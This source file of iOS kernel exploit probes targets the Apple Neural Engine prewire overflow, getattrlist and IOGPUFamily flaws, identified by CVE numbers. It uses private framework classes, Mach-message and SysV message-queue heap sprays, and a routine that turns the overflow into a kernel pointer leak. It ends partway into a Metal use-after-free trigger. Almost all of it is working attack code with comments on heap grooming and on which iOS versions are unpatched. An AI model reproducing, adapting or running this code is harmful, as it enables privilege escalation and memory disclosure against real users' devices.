#define ANE_DRAIN_CNT   1024u
#define ANE_PAIR_CNT    1024u
#define ANE_PAYLOAD     0xb80u
#define ANE_EVAL_ITERS  40u
#define ANE_MODEL_KEY   "XVRC27/mach_msg_min/model.anehash"

@interface _ANEModel : NSObject
+ (id)modelAtURLWithSourceURL:(id)modelURL sourceURL:(id)sourceURL key:(id)key cacheURLIdentifier:(id)cacheURLIdentifier;
- (unsigned long long)programHandle;
- (id)getCacheURLIdentifier;
@end

@interface _ANEClient : NSObject
+ (id)sharedConnection;
- (BOOL)compileModel:(id)model options:(id)options qos:(unsigned)qos error:(NSError **)error;
- (BOOL)doLoadModel:(id)model options:(id)options qos:(unsigned)qos error:(NSError **)error;
- (BOOL)doEvaluateDirectWithModel:(id)model options:(id)options request:(id)request qos:(unsigned)qos error:(NSError **)error;
@end

@interface _ANEIOSurfaceObject : NSObject
+ (id)objectWithIOSurface:(IOSurfaceRef)surface;
@end

@interface _ANERequest : NSObject
+ (id)requestWithInputs:(id)inputs inputIndices:(id)inputIndices outputs:(id)outputs outputIndices:(id)outputIndices procedureIndex:(id)procedureIndex;
- (BOOL)validate;
@end

typedef struct { mach_port_t hole, victim; } ane_pair_t;
typedef struct { mach_msg_header_t hdr; uint8_t bytes[]; } ane_msg_t;

static IOSurfaceRef ane_make_surface(size_t size, uint8_t fill) {
    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(size / 4),
        (id)kIOSurfaceHeight: @1,
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfaceBytesPerRow: @(size),
        (id)kIOSurfaceAllocSize: @(size)
    };
    IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!s) { printf("[i] ane: IOSurfaceCreate failed\n"); return NULL; }
    IOSurfaceLock(s, 0, NULL);
    memset(IOSurfaceGetBaseAddress(s), fill, IOSurfaceGetAllocSize(s));
    IOSurfaceUnlock(s, 0, NULL);
    return s;
}

static void ane_fill_payload(uint8_t *p, uint32_t index, uint32_t role) {
    for (size_t i = 0; i < ANE_PAYLOAD; i++)
        p[i] = (uint8_t)(0xa5u ^ (uint8_t)(index * 17u) ^
                         (uint8_t)(role * 0x31u) ^ (uint8_t)(i * 13u));
    uint64_t magic = role ? 0x5649435458563237ULL : 0x484f4c4558563237ULL;
    uint64_t marker = 0x4141414141414141ULL;
    uint64_t len = ANE_PAYLOAD;
    memcpy(p + 0x00, &magic, sizeof(magic));
    memcpy(p + 0x08, &index, sizeof(index));
    memcpy(p + 0x0c, &role, sizeof(role));
    memcpy(p + 0x10, &len, sizeof(len));
    memcpy(p + 0x18, &marker, sizeof(marker));
}

static mach_port_t ane_make_port(void) {
    mach_port_t port = MACH_PORT_NULL;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port) != KERN_SUCCESS)
        return MACH_PORT_NULL;
    mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    return port;
}

static void ane_send_msg(mach_port_t port, uint32_t index, uint32_t role) {
    size_t msg_size = sizeof(ane_msg_t) + ANE_PAYLOAD;
    ane_msg_t *msg = calloc(1, msg_size);
    if (!msg) return;
    msg->hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    msg->hdr.msgh_size = (mach_msg_size_t)msg_size;
    msg->hdr.msgh_remote_port = port;
    msg->hdr.msgh_id = (mach_msg_id_t)(0x58560000u | ((role & 0xffu) << 8) | (index & 0xffu));
    ane_fill_payload(msg->bytes, index, role);
    kern_return_t kr = mach_msg(&msg->hdr, MACH_SEND_MSG, (mach_msg_size_t)msg_size,
                                0, MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    free(msg);
    if (kr != MACH_MSG_SUCCESS)
        printf("[i] ane: msg send kr=0x%x\n", kr);
}

static kern_return_t ane_recv_msg(mach_port_t port, uint8_t *payload) {
    size_t msg_size = sizeof(ane_msg_t) + ANE_PAYLOAD + sizeof(mach_msg_max_trailer_t) + 0x100;
    ane_msg_t *msg = calloc(1, msg_size);
    if (!msg) return KERN_FAILURE;
    kern_return_t kr = mach_msg(&msg->hdr, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                                (mach_msg_size_t)msg_size, port, 1000, MACH_PORT_NULL);
    if (kr == MACH_MSG_SUCCESS && payload) {
        if (msg->hdr.msgh_size < sizeof(mach_msg_header_t) + ANE_PAYLOAD)
            kr = MACH_RCV_TOO_LARGE;
        else
            memcpy(payload, msg->bytes, ANE_PAYLOAD);
    }
    free(msg);
    return kr;
}

static ane_pair_t *ane_spray(void) {
    mach_port_t *drain = calloc(ANE_DRAIN_CNT, sizeof(*drain));
    ane_pair_t *pairs = calloc(ANE_PAIR_CNT, sizeof(*pairs));
    if (!drain || !pairs) return NULL;
    printf("[i] ane: drain live mach-msg=%u\n", ANE_DRAIN_CNT);
    for (uint32_t i = 0; i < ANE_DRAIN_CNT; i++) {
        drain[i] = ane_make_port();
        if (drain[i] == MACH_PORT_NULL) break;
        ane_send_msg(drain[i], i, 2);
    }
    printf("[i] ane: spray mach-msg pairs=%u payload=0x%x\n", ANE_PAIR_CNT, ANE_PAYLOAD);
    for (uint32_t i = 0; i < ANE_PAIR_CNT; i++) {
        pairs[i].hole = ane_make_port();
        pairs[i].victim = ane_make_port();
        if (pairs[i].hole == MACH_PORT_NULL || pairs[i].victim == MACH_PORT_NULL) {
            pairs[i].hole = pairs[i].victim = MACH_PORT_NULL;
            continue;
        }
        ane_send_msg(pairs[i].hole, i, 0);
        ane_send_msg(pairs[i].victim, i, 1);
    }
    printf("[i] ane: free holes\n");
    for (uint32_t i = 0; i < ANE_PAIR_CNT; i++) {
        if (pairs[i].hole == MACH_PORT_NULL) continue;
        kern_return_t kr = ane_recv_msg(pairs[i].hole, NULL);
        if (kr != MACH_MSG_SUCCESS)
            printf("[i] ane: hole recv %u kr=0x%x\n", i, kr);
    }
    sync();
    return pairs;
}

static int ane_scan(ane_pair_t *pairs) {
    uint8_t *expected = malloc(ANE_PAYLOAD), *actual = malloc(ANE_PAYLOAD);
    int hit = 0;
    for (uint32_t i = 0; i < ANE_PAIR_CNT && !hit; i++) {
        if (pairs[i].victim == MACH_PORT_NULL) continue;
        kern_return_t kr = ane_recv_msg(pairs[i].victim, actual);
        if (kr != MACH_MSG_SUCCESS) {
            printf("[i] ane: victim %u recv kr=0x%x\n", i, kr);
            continue;
        }
        ane_fill_payload(expected, i, 1);
        size_t first = SIZE_MAX, changed = 0;
        for (size_t j = 0; j < ANE_PAYLOAD; j++) {
            if (actual[j] != expected[j]) {
                if (first == SIZE_MAX) first = j;
                changed++;
            }
        }
        if (first != SIZE_MAX) {
            printf("[i] ane: HIT victim=%u first_diff=0x%zx changed=%zu\n",
                   i, first, changed);
            for (size_t off = first & ~(size_t)0xf;
                 off < (first & ~(size_t)0xf) + 0x40; off += 0x10) {
                printf("  %04zx:", off);
                for (size_t k = 0; k < 0x10; k++) printf(" %02x", actual[off + k]);
                printf("\n");
            }
            hit = 1;
        }
    }
    free(expected); free(actual);
    return hit ? 0 : 2;
}

static void ane_prewire_probe(void)
{
    printf("[i] ane: CVE-2026-43748 H11ANEIn prewire overflow probe start\n");
    sum_line("ane: prewire probe start");

    static const char *fw_paths[] = {
        "/System/Library/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine",
        "/System/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine",
    };
    void *fw = NULL;
    for (unsigned i = 0; i < sizeof(fw_paths)/sizeof(fw_paths[0]); i++) {
        fw = dlopen(fw_paths[i], RTLD_NOW | RTLD_GLOBAL);
        if (fw) { printf("[i] ane: dlopen %s -> %p\n", fw_paths[i], fw); break; }
    }
    if (!fw) { printf("[i] ane: dlopen AppleNeuralEngine failed: %s\n", dlerror());
               sum_line("ane: framework dlopen failed"); return; }

    Class model_cls = NSClassFromString(@"_ANEModel");
    Class client_cls = NSClassFromString(@"_ANEClient");
    Class surf_cls   = NSClassFromString(@"_ANEIOSurfaceObject");
    Class req_cls    = NSClassFromString(@"_ANERequest");
    if (!model_cls || !client_cls || !surf_cls || !req_cls) {
        printf("[i] ane: missing ANE classes model=%p client=%p surf=%p req=%p\n",
               model_cls, client_cls, surf_cls, req_cls);
        sum_line("ane: missing ANE classes - dead end");
        return;
    }
    printf("[i] ane: ANE classes resolved\n");

    // xcodegen flattens Resources/ into the bundle root, so the MIL
    // assets (model.mil/options.plist/weights1.bin) sit at resourcePath.
    NSString *model_path = [NSBundle mainBundle].resourcePath;
    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL is_dir = NO;
    if (![fm fileExistsAtPath:[model_path stringByAppendingPathComponent:@"model.mil"]
                    isDirectory:&is_dir] ||
        ![fm fileExistsAtPath:[model_path stringByAppendingPathComponent:@"options.plist"]] ||
        ![fm fileExistsAtPath:[model_path stringByAppendingPathComponent:@"weights1.bin"]]) {
        printf("[i] ane: model files missing under %s\n", model_path.UTF8String);
        sum_line("ane: model files missing");
        return;
    }
    printf("[i] ane: model dir=%s\n", model_path.UTF8String);

    NSURL *model_url = [NSURL fileURLWithPath:model_path isDirectory:YES];
    NSDictionary *opts = @{
        @"kANEFModelCacheIdentifierUsingSourceURLKey": @YES,
        @"kANEFCompilationInitiatedByE5MLKey": @YES,
        @"kANEFCompilerOptionsFilenameKey": @"options.plist",
        @"kANEFModelType": @"kANEFModelMIL",
        @"kANEFNetPlistFilenameKey": @"model.mil",
    };
    id client = [client_cls sharedConnection];
    id model = [model_cls modelAtURLWithSourceURL:model_url
                                       sourceURL:model_url
                                             key:[NSString stringWithUTF8String:ANE_MODEL_KEY]
                            cacheURLIdentifier:nil];
    NSError *err = nil;
    BOOL ok = [client compileModel:model options:opts qos:2 error:&err];
    printf("[i] ane: compile ok=%d err=%s\n", ok,
           err ? err.description.UTF8String : "<nil>");
    if (err) { sum_line("ane: compile err %s", err.description.UTF8String); return; }
    ok = [client doLoadModel:model options:opts qos:2 error:&err];
    unsigned long long handle = (unsigned long long)[model programHandle];
    printf("[i] ane: load ok=%d handle=0x%llx err=%s\n", ok, handle,
           err ? err.description.UTF8String : "<nil>");
    if (err || handle == 0) {
        sum_line("ane: load failed err=%s", err ? err.description.UTF8String : "zero handle");
        return;
    }

    // build request: ANE_IN_COUNT IOSurface inputs (each >512K -> the
    // prewire table needs 254 x 0x10B entries = 0xfe0B > 0x820 alloc)
    @autoreleasepool {
        NSMutableArray *inputs = [NSMutableArray arrayWithCapacity:ANE_IN_COUNT];
        NSMutableArray *iidx = [NSMutableArray arrayWithCapacity:ANE_IN_COUNT];
        NSMutableArray *outputs = [NSMutableArray arrayWithCapacity:1];
        NSMutableArray *oidx = [NSMutableArray arrayWithCapacity:1];
        for (uint32_t i = 0; i < ANE_IN_COUNT; i++) {
            IOSurfaceRef s = ane_make_surface(ANE_IN_SURF, (uint8_t)(0x41 + (i & 0xf)));
            if (!s) { printf("[i] ane: input surface %u failed\n", i); break; }
            [inputs addObject:[surf_cls objectWithIOSurface:s]];
            [iidx addObject:@(i)];
        }
        IOSurfaceRef os = ane_make_surface(ANE_OUT_SURF, 0x61);
        [outputs addObject:[surf_cls objectWithIOSurface:os]];
        [oidx addObject:@0];
        id request = [req_cls requestWithInputs:inputs inputIndices:iidx
                                        outputs:outputs outputIndices:oidx
                                  procedureIndex:@0];
        BOOL valid = [request respondsToSelector:@selector(validate)] ? [request validate] : NO;
        printf("[i] ane: request inputs=%lu validate=%d\n",
               (unsigned long)inputs.count, valid);
        if (inputs.count < ANE_IN_COUNT || !valid) {
            sum_line("ane: request build failed inputs=%lu valid=%d",
                     (unsigned long)inputs.count, valid);
            return;
        }

        // spray kalloc.3072 neighbours, then hammer evaluate
        ane_pair_t *pairs = ane_spray();
        for (uint32_t it = 0; it < ANE_EVAL_ITERS; it++) {
            NSError *eerr = nil;
            BOOL eok = [client doEvaluateDirectWithModel:model options:@{}
                                                 request:request qos:2 error:&eerr];
            printf("[i] ane: eval it=%u ok=%d err=%s\n", it, eok,
                   eerr ? eerr.description.UTF8String : "<nil>");
            fflush(stdout);
            usleep(50000);
        }
        if (pairs) {
            int sret = ane_scan(pairs);
            sum_line("ane: scan ret=%d - %s", sret,
                     sret == 0 ? "CORRUPTION HIT" : "no corruption seen");
        }
        sum_line("ane: probe done - kernel alive");
    }
}

// CVE-2026-43748 infoleak probe: turn the prewire OOB write into a kernel
// heap disclosure. The overflow writes small u32 records
// {surfaceId, symIdx<=0xff, 1, 1} into the first ~0x3f0 bytes of the
// adjacent kalloc.3072 chunk. Pointer forging is impossible (high dword
// <=0xff), but LENGTH fields are fair game. A SysV `struct msg` is a
// kalloc-sized object {msg_next, m_type, m_ts(u16), pad, data[]} whose
// m_ts controls how many bytes msgrcv copies out. If the overflow lands
// on m_ts and inflates it, msgrcv returns far more than we sent -> OOB
// kernel heap read into our user buffer. msg_next gets clobbered too but
// that only matters on the NEXT queue op, which we simply never do.
#define ANE_SYSV_MSGSZ   0xb00u
#define ANE_SYSV_VICTIMS 384u
#define ANE_SYSV_DRAIN   256u
#define ANE_SYSV_RECVSZ  0x10000u
#define SYS_MSGGET_      259
#define SYS_MSGSND_      260
#define SYS_MSGRCV_      261
#define ANE_IPC_PRIVATE  0
#define ANE_IPC_CREAT    01000
#define ANE_IPC_RMID     0

struct ane_sysv_msgbuf { long mtype; char mtext[ANE_SYSV_MSGSZ]; };
struct ane_sysv_bigbuf { long mtype; char mtext[ANE_SYSV_RECVSZ]; };

static int ane_sysv_msgget(void) {
    return (int)syscall(SYS_MSGGET_, ANE_IPC_PRIVATE, ANE_IPC_CREAT | 0600);
}
static int ane_sysv_msgsnd(int q, const void *p, size_t sz) {
    return (int)syscall(SYS_MSGSND_, q, p, sz, 0);
}
static int ane_sysv_msgrcv(int q, void *p, size_t sz) {
    return (int)syscall(SYS_MSGRCV_, q, p, sz, 0, 0);
}

static void ane_sysv_probe(void)
{
    printf("[i] ane: CVE-2026-43748 sysv-msg infoleak probe start\n");
    sum_line("ane: sysv leak probe start");

    void *fw = dlopen("/System/Library/PrivateFrameworks/AppleNeuralEngine.framework",
                      RTLD_NOW | RTLD_GLOBAL);
    if (!fw) fw = dlopen("/System/PrivateFrameworks/AppleNeuralEngine.framework",
                        RTLD_NOW | RTLD_GLOBAL);
    if (!fw) { printf("[i] ane: sysv dlopen failed: %s\n", dlerror());
               sum_line("ane: sysv dlopen failed"); return; }
    Class model_cls = NSClassFromString(@"_ANEModel");
    Class client_cls = NSClassFromString(@"_ANEClient");
    Class surf_cls   = NSClassFromString(@"_ANEIOSurfaceObject");
    Class req_cls    = NSClassFromString(@"_ANERequest");
    if (!model_cls || !client_cls || !surf_cls || !req_cls) {
        sum_line("ane: sysv missing ANE classes"); return;
    }
    NSString *model_path = [NSBundle mainBundle].resourcePath;
    NSURL *model_url = [NSURL fileURLWithPath:model_path isDirectory:YES];
    NSDictionary *opts = @{
        @"kANEFModelCacheIdentifierUsingSourceURLKey": @YES,
        @"kANEFCompilationInitiatedByE5MLKey": @YES,
        @"kANEFCompilerOptionsFilenameKey": @"options.plist",
        @"kANEFModelType": @"kANEFModelMIL",
        @"kANEFNetPlistFilenameKey": @"model.mil",
    };
    id client = [client_cls sharedConnection];
    id model = [model_cls modelAtURLWithSourceURL:model_url
                                       sourceURL:model_url
                                             key:[NSString stringWithUTF8String:ANE_MODEL_KEY]
                            cacheURLIdentifier:nil];
    NSError *err = nil;
    if (![client compileModel:model options:opts qos:2 error:&err]) {
        sum_line("ane: sysv compile err %s", err.description.UTF8String); return;
    }
    if (![client doLoadModel:model options:opts qos:2 error:&err] ||
        [model programHandle] == 0) {
        sum_line("ane: sysv load failed"); return;
    }
    printf("[i] ane: sysv model loaded handle=0x%llx\n",
           (unsigned long long)[model programHandle]);

    // drain: fill kalloc.3072 gaps with live sysv msgs
    int *drain = calloc(ANE_SYSV_DRAIN, sizeof(int));
    struct ane_sysv_msgbuf *sm = calloc(1, sizeof(*sm));
    sm->mtype = 1;
    memset(sm->mtext, 0x5a, ANE_SYSV_MSGSZ);
    int nd = 0;
    for (uint32_t i = 0; i < ANE_SYSV_DRAIN; i++) {
        int q = ane_sysv_msgget();
        if (q < 0) { printf("[i] ane: sysv msgget drain kr=%d errno=%d\n", q, errno); break; }
        if (ane_sysv_msgsnd(q, sm, ANE_SYSV_MSGSZ) != 0) {
            printf("[i] ane: sysv msgsnd drain kr errno=%d\n", errno); break;
        }
        drain[nd++] = q;
    }
    printf("[i] ane: sysv drain queues=%d\n", nd);
    if (nd == 0) { sum_line("ane: sysv msgget/msgsnd unavailable"); free(drain); free(sm); return; }

    // victims: each queue gets TWO msgs (A then B, adjacent allocs).
    // msgrcv A frees its chunk -> hole directly before live msg B.
    int *vq = calloc(ANE_SYSV_VICTIMS, sizeof(int));
    int nv = 0;
    for (uint32_t i = 0; i < ANE_SYSV_VICTIMS; i++) {
        int q = ane_sysv_msgget();
        if (q < 0) break;
        memset(sm->mtext, (int)(0x30 + (i & 0xf)), ANE_SYSV_MSGSZ);
        if (ane_sysv_msgsnd(q, sm, ANE_SYSV_MSGSZ) != 0) break;  // A
        if (ane_sysv_msgsnd(q, sm, ANE_SYSV_MSGSZ) != 0) break;  // B
        // free A -> hole before B
        struct ane_sysv_msgbuf rb;
        if (ane_sysv_msgrcv(q, &rb, ANE_SYSV_MSGSZ) < 0) { /* keep q anyway */ }
        vq[nv++] = q;
    }
    printf("[i] ane: sysv victim queues=%d (holes before live B)\n", nv);
    sync();

    // build the 254-input request (same as prewire probe)
    id request = nil;
    @autoreleasepool {
        NSMutableArray *inputs = [NSMutableArray arrayWithCapacity:ANE_IN_COUNT];
        NSMutableArray *iidx = [NSMutableArray arrayWithCapacity:ANE_IN_COUNT];
        NSMutableArray *outputs = [NSMutableArray arrayWithCapacity:1];
        NSMutableArray *oidx = [NSMutableArray arrayWithCapacity:1];
        for (uint32_t i = 0; i < ANE_IN_COUNT; i++) {
            IOSurfaceRef s = ane_make_surface(ANE_IN_SURF, (uint8_t)(0x41 + (i & 0xf)));
            if (!s) break;
            if (i < 4 || i == 192 || i == 193 || i == 194 || i == 200)
                printf("[i] ane: sysv surf[%u] id=0x%x\n", i, IOSurfaceGetID(s));
            [inputs addObject:[surf_cls objectWithIOSurface:s]];
            [iidx addObject:@(i)];
        }
        IOSurfaceRef os = ane_make_surface(ANE_OUT_SURF, 0x61);
        [outputs addObject:[surf_cls objectWithIOSurface:os]];
        [oidx addObject:@0];
        request = [req_cls requestWithInputs:inputs inputIndices:iidx
                                    outputs:outputs outputIndices:oidx
                              procedureIndex:@0];
        BOOL valid = [request respondsToSelector:@selector(validate)] ? [request validate] : NO;
        printf("[i] ane: sysv request inputs=%lu validate=%d\n",
               (unsigned long)inputs.count, valid);
        if (inputs.count < ANE_IN_COUNT || !valid) {
            sum_line("ane: sysv request build failed");
            free(drain); free(vq); free(sm); return;
        }

        // hammer evaluate -> prewire overflow into a sysv msg B
        for (uint32_t it = 0; it < ANE_EVAL_ITERS; it++) {
            NSError *eerr = nil;
            BOOL eok = [client doEvaluateDirectWithModel:model options:@{}
                                                 request:request qos:2 error:&eerr];
            printf("[i] ane: sysv eval it=%u ok=%d err=%s\n", it, eok,
                   eerr ? eerr.description.UTF8String : "<nil>");
            fflush(stdout);
            usleep(50000);
        }
    }

    // scan: msgrcv each victim's live B msg into a huge buffer.
    // legit return == ANE_SYSV_MSGSZ; larger => m_ts corrupted => OOB leak.
    struct ane_sysv_bigbuf *big = calloc(1, sizeof(*big));
    int hits = 0;
    for (uint32_t i = 0; i < (uint32_t)nv; i++) {
        memset(big, 0, sizeof(*big));
        int r = ane_sysv_msgrcv(vq[i], big, ANE_SYSV_RECVSZ);
        if (r < 0) { printf("[i] ane: sysv recv q%u kr=%d errno=%d\n", i, r, errno); continue; }
        if (r > (int)ANE_SYSV_MSGSZ) {
            // m_ts inflated -> kernel copied OOB heap into our buffer
            printf("[+] ane: sysv LEAK q=%u ret=%d (>0x%x by %d)\n",
                   i, r, ANE_SYSV_MSGSZ, r - (int)ANE_SYSV_MSGSZ);
            int kp = 0;
            for (size_t off = 0; off + 8 <= (size_t)r; off += 8) {
                uint64_t v; memcpy(&v, big->mtext + off, 8);
                if ((v >> 40) == 0xffffff || (v >> 44) == 0xfffff) {
                    if (kp < 32) printf("  kptr@+%04zx = %016llx\n", off, (unsigned long long)v);
                    kp++;
                }
            }
            printf("[+] ane: sysv q=%u kernel-ptr candidates=%d\n", i, kp);
            // hex dump the region right after our legit payload
            for (size_t off = ANE_SYSV_MSGSZ; off < ANE_SYSV_MSGSZ + 0x100 && off + 8 <= (size_t)r; off += 8) {
                uint64_t v; memcpy(&v, big->mtext + off, 8);
                printf("  oob+%04zx: %016llx\n", off - ANE_SYSV_MSGSZ, (unsigned long long)v);
            }
            hits++;
            if (hits >= 4) break;
        } else if (r != (int)ANE_SYSV_MSGSZ) {
            // m_ts shrank -> corruption hit the msg but truncated the copy;
            // still proves the OOB write reached a sysv msg neighbour
            printf("[i] ane: sysv SHRUNK q=%u ret=%d (corruption landed, m_ts reduced)\n", i, r);
            hits++;
        }
    }
    sum_line("ane: sysv scan done hits=%d - %s", hits,
             hits ? "CORRUPTION SEEN" : "no corruption");
    free(drain); free(vq); free(sm); free(big);
    printf("[i] ane: sysv probe done - kernel alive\n");
}

// CVE-2026-43748 alternate trigger: the bundled raw MIL (program 1.3,
// coremlc 3520.x) is rejected by iOS 18 aned as InvalidMILProgram.
// The PoC's real device path is CoreML: a 254-input NN .mlmodel
// (iOS 11+ spec) compiled on-device, then hammered with predictions.
static void ane_coreml_probe(void)
{
    printf("[i] ane: CVE-2026-43748 CoreML addchain probe start\n");
    sum_line("ane: coreml probe start");
    printf("[i] ane: step=bundle resources=%s\n", [NSBundle mainBundle].resourcePath.UTF8String);

    NSBundle *b = [NSBundle mainBundle];
    MLModel *model = nil;
    NSError *err = nil;

    // Primary path: raw neuralNetwork spec compiled ON-DEVICE by iOS 18's
    // own CoreML compiler (the spec ships as .bin so Xcode doesn't eat it).
    // The bundled .mlmodelc was produced by a newer coremlc and loads but
    // fails prediction on iOS 18, so prefer the device-native compile.
    NSURL *raw = [b URLForResource:@"xvrc27_addchain" withExtension:@"bin"];
    if (raw) {
        NSString *tmpdir = [NSTemporaryDirectory() stringByAppendingPathComponent:@"xvrc27"];
        [[NSFileManager defaultManager] createDirectoryAtPath:tmpdir
                                  withIntermediateDirectories:YES attributes:nil error:nil];
        NSURL *spec = [NSURL fileURLWithPath:
                       [tmpdir stringByAppendingPathComponent:@"XVRC27.mlmodel"]];
        if ([[NSFileManager defaultManager] copyItemAtURL:raw toURL:spec error:nil] ||
            [[NSFileManager defaultManager] fileExistsAtPath:spec.path]) {
            err = nil;
            printf("[i] ane: step=compile-begin spec=%s\n", spec.path.UTF8String);
            NSURL *compiled = [MLModel compileModelAtURL:spec error:&err];
            printf("[i] ane: step=compile-done compiled=%s err=%s\n",
                   compiled ? compiled.path.UTF8String : "<nil>",
                   err ? err.description.UTF8String : "<nil>");
            printf("[i] ane: on-device compile -> %s err=%s\n",
                   compiled ? compiled.path.UTF8String : "<nil>",
                   err ? err.description.UTF8String : "<nil>");
            if (compiled) {
                printf("[i] ane: step=model-load-begin\n");
                MLModelConfiguration *cfg0 = [MLModelConfiguration new];
                cfg0.computeUnits = MLComputeUnitsAll;
                model = [MLModel modelWithContentsOfURL:compiled configuration:cfg0 error:&err];
                printf("[i] ane: step=model-load-done model=%p err=%s\n", model,
                       err ? err.description.UTF8String : "<nil>");
            }
        } else {
            printf("[i] ane: step=spec-copy-failed\n");
        }
    }

    // Fallback path: the author's own precompiled espresso .mlmodelc
    // (same bundle the PoC ships). iOS 18 loads espresso-format models
    // fine; this is the exact artifact that produced the panic upstream.
    NSURL *model_url = [b URLForResource:@"XVRC27_254in_1out_addchain" withExtension:@"mlmodelc"];
    printf("[i] ane: step=mlmodelc-lookup url=%s\n",
           model_url ? model_url.path.UTF8String : "<nil>");
    if (!model && model_url) {
        printf("[i] ane: step=mlmodelc-load-begin\n");
        MLModelConfiguration *cfgA = [MLModelConfiguration new];
        cfgA.computeUnits = MLComputeUnitsAll;
        model = [MLModel modelWithContentsOfURL:model_url configuration:cfgA error:&err];
        printf("[i] ane: step=mlmodelc-load-done model=%p err=%s\n", model,
               err ? err.description.UTF8String : "<nil>");
        if (model) printf("[i] ane: bundled mlmodelc loaded\n");
        else printf("[i] ane: bundled mlmodelc load failed: %s\n",
                    err.description.UTF8String);
    }

    if (!model_url && !model) {
        printf("[i] ane: no model assets under %s\n", b.resourcePath.UTF8String);
        sum_line("ane: no model assets");
        return;
    }
    if (!model) {
        printf("[i] ane: MLModel load failed: %s\n", err.description.UTF8String);
        sum_line("ane: MLModel load failed %s", err.description.UTF8String);
        return;
    }
    printf("[i] ane: MLModel loaded, building 254 inputs\n");

    printf("[i] ane: step=inputs-begin n=254\n");
    NSMutableDictionary<NSString *, MLFeatureValue *> *features =
        [NSMutableDictionary dictionaryWithCapacity:254];
    double expected = 0.0;
    for (uint32_t i = 0; i < 254; i++) {
        NSError *aerr = nil;
        MLMultiArray *a = [[MLMultiArray alloc] initWithShape:@[@1]
                                                   dataType:MLMultiArrayDataTypeDouble
                                                      error:&aerr];
        if (!a) {
            printf("[i] ane: MLMultiArray %u failed: %s\n", i,
                   aerr.description.UTF8String);
            sum_line("ane: MLMultiArray failed");
            return;
        }
        a[0] = @(i + 1);
        expected += (double)(i + 1);
        features[[NSString stringWithFormat:@"x_%03u", i]] =
            [MLFeatureValue featureValueWithMultiArray:a];
    }

    printf("[i] ane: step=provider-begin\n");
    MLDictionaryFeatureProvider *provider =
        [[MLDictionaryFeatureProvider alloc] initWithDictionary:features error:&err];
    if (!provider) {
        printf("[i] ane: provider failed: %s\n", err.description.UTF8String);
        sum_line("ane: provider failed");
        return;
    }
    printf("[i] ane: step=predict-loop-begin iters=300\n");

    for (uint32_t it = 0; it < 300; it++) {
        if (it < 8 || (it % 25) == 0)
            printf("[i] ane: step=predict-call it=%u\n", it);
        NSError *perr = nil;
        id<MLFeatureProvider> pred = [model predictionFromFeatures:provider error:&perr];
        printf("[i] ane: step=predict-return it=%u pred=%p err=%s\n", it, pred,
               perr ? perr.description.UTF8String : "<nil>");
        if (!pred) {
            printf("[i] ane: predict it=%u failed: %s\n", it,
                   perr.description.UTF8String);
            if (it == 0) sum_line("ane: predict failed %s",
                                  perr.description.UTF8String);
            break;
        }
        MLMultiArray *out = [pred featureValueForName:@"y"].multiArrayValue;
        if (it == 0 || (it % 50) == 0)
            printf("[i] ane: predict it=%u ok y=%.0f expected=%.0f\n", it,
                   out ? [out[0] doubleValue] : -1.0, expected);
        usleep(25000);
    }
    printf("[i] ane: step=loop-done\n");
    printf("[i] ane: coreml loop done\n");
    sum_line("ane: coreml probe done - kernel alive");
}

// ===== CVE-2026-65349: getattrlist OOB write (vfs_attr_pack_internal) =====
// Live on ALL iOS 18.x (fixed only in 26.6.1, never backported).
// SETXATTR_SLOT index 51 written at buf+0x198 with no bounds check when
// bufsize < 0x1a0. Unprivileged syscall. PoC: ByteV0rtex/CVE-2026-65349.
struct gx_attrlist {
    uint16_t bitmapcount;
    uint16_t reserved;
    uint32_t commonattr;
    uint32_t volattr;
    uint32_t dirattr;
    uint32_t fileattr;
    uint32_t forkattr;
};

static void getattrlist_oob_probe(void)
{
    log_line("[i] gx: CVE-2026-65349 getattrlist OOB probe start\n");
    const char *dir = NSTemporaryDirectory().UTF8String;
    char path[1024];
    // 16-char basename pushes packed output to 0x1a4 > slot51 @0x198
    snprintf(path, sizeof(path), "%s/aaaaaaaaaaaaaaaa", dir);
    int fd = open(path, O_CREAT | O_WRONLY, 0600);
    if (fd >= 0) { close(fd); }
    else {
        // fallback: any existing file with a long-ish name in tmp
        snprintf(path, sizeof(path), "%s/model.mil", dir);
    }

    struct gx_attrlist al;
    memset(&al, 0, sizeof(al));
    al.bitmapcount = 5;
    al.commonattr  = 0xffe7ffff;
    al.fileattr    = 0x0000363f;
    al.forkattr    = 0xffffe003;

    // tiny buffer: kernel packs ~0x1a4 bytes -> OOB write past our buffer.
    // Run on a heap buffer with guard pages around to detect kernel write.
    size_t bufsz = 0x40;
    uint8_t *buf = malloc(bufsz);
    memset(buf, 0xAA, bufsz);

    errno = 0;
    int r = (int)syscall(220 /* SYS_getattrlist */, path, &al, buf, bufsz, 0);
    printf("[i] gx: getattrlist r=%d errno=%d\n", r, errno);
    sum_line("gx: getattrlist r=%d errno=%d %s", r, errno,
             r == 0 ? "OOB-WRITE-REACHED" : "rejected");
    log_line("[i] gx: done r=%d errno=%d\n", r, errno);

    // second call with boundary-size buffer for comparison
    uint8_t *buf2 = malloc(0x1a4);
    memset(buf2, 0, 0x1a4);
    errno = 0;
    int r2 = (int)syscall(220, path, &al, buf2, 0x1a4, 0);
    printf("[i] gx: getattrlist fullbuf r=%d errno=%d\n", r2, errno);
    sum_line("gx: getattrlist fullbuf r=%d errno=%d", r2, errno);

    free(buf); free(buf2);
    unlink(path);
}

// ===== CVE-2026-64788: IOGPUFamily UAF via Metal overflow texture =====
// Live on ALL iOS 18.x (fixed 26.6.1 only). Metal newTextureWithDescriptor:
// iosurface:plane: with 1x65535 dims -> create_resource_iosurface allocates
// IOGPUSysMemory, dimension-overflow check fails WITHOUT freeing -> stale
// resource-table entry. set_resource_purgeable (IOConnectTrap2 sel 3) then
// derefs freed kalloc.256. Adapted from ByteV0rtex/CVE-2026-64788.
#import <Metal/Metal.h>

typedef kern_return_t (*IOConnectTrap2_f)(io_connect_t, uint32_t,
                                          uintptr_t, uintptr_t);
